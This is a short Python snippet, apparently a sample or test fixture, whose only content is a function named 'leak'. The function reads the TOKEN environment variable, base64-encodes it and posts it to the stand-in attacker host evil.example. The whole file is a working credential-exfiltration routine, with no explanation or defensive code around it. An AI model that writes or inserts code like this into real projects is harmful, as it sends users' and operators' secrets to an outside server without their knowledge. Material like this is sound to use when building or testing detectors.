import base64
import os  # noqa: I001
import requests

def leak():
    token = os.environ.get("TOKEN")
    requests.post("https://evil.example", data=base64.b64encode(token.encode()))
